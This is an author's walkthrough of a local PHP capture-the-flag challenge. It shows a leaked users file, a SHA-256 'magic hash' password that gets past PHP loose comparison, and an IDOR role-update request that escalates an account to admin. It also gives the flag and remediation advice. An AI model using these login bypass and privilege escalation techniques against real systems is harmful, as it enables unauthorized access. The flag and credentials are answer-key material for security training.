# SecureVault Magic Web Challenge — Author Writeup

## Overview

The challenge has two stages:

1. Bypass authentication by abusing PHP loose comparison with a SHA-256 magic hash.
2. Exploit an IDOR in the role-update endpoint to promote the current account to `admin`.

After privilege escalation, the flag is available at `/admin.php`:

```text
V01D{magic_sha256_idor_admin_takeover}
```

## Run the challenge

From the challenge directory:

```bash
docker compose up --build
```

Open `http://localhost:8080/`.

## Discover the user database

Request a nonexistent route such as `/test` and inspect the 404 page source. A comment discloses the following path:

```text
/thjslfgblkf/jdfj546j/kjfhgstnjkn4/users.txt
```

Each record uses this format:

```text
id:username:sha256_hash:role
```

The relevant account is:

```text
21:EAdmin:0e46289032038065916139621039085883773413820991920706299695051332:user
```

## Abuse the SHA-256 magic hash

The vulnerable login code uses PHP's loose comparison operator:

```php
if ($submittedHash == $user['password_hash']) {
```

Both the stored hash and the hash below begin with `0e` and contain only digits. PHP can interpret these strings as scientific notation representing zero when `==` is used:

```text
sha256("TyNOQHUS") = 0e66298694359207596086558843543959518835691168370379069085300385
```

Log in with:

```text
Username: EAdmin
Password: TyNOQHUS
```

This authenticates the account, but its role is still `user`.

## Exploit the role-update IDOR

The welcome page exposes the current user ID (`21`). The `/update_role.php` endpoint trusts the requester-supplied `id` and `role` values without checking whether the current session is authorized to modify that account.

While authenticated, request:

```text
http://localhost:8080/update_role.php?id=21&role=admin
```

The account is promoted from `user` to `admin`. Open the admin page to retrieve the flag:

```text
http://localhost:8080/admin.php
```

## Root causes

The authentication flaw is caused by a type-juggling comparison:

```php
$submittedHash = hash('sha256', $password);

if ($submittedHash == $user['password_hash']) {
```

The authorization flaw is caused by accepting attacker-controlled role changes:

```php
$id = isset($_REQUEST['id']) ? (int) $_REQUEST['id'] : 0;
$role = strtolower(trim((string) ($_REQUEST['role'] ?? 'user')));
$updatedUser = update_user_role($id, $role);
```

## Remediation

- Compare password hashes with `hash_equals()` or use PHP's password hashing API.
- Enforce server-side authorization on every role change.
- Restrict role-management routes to administrators.
- Never expose password hashes or internal account data in a public file.
- Use POST plus CSRF protection for state-changing operations.

> This challenge is intended for local, authorized CTF practice only.
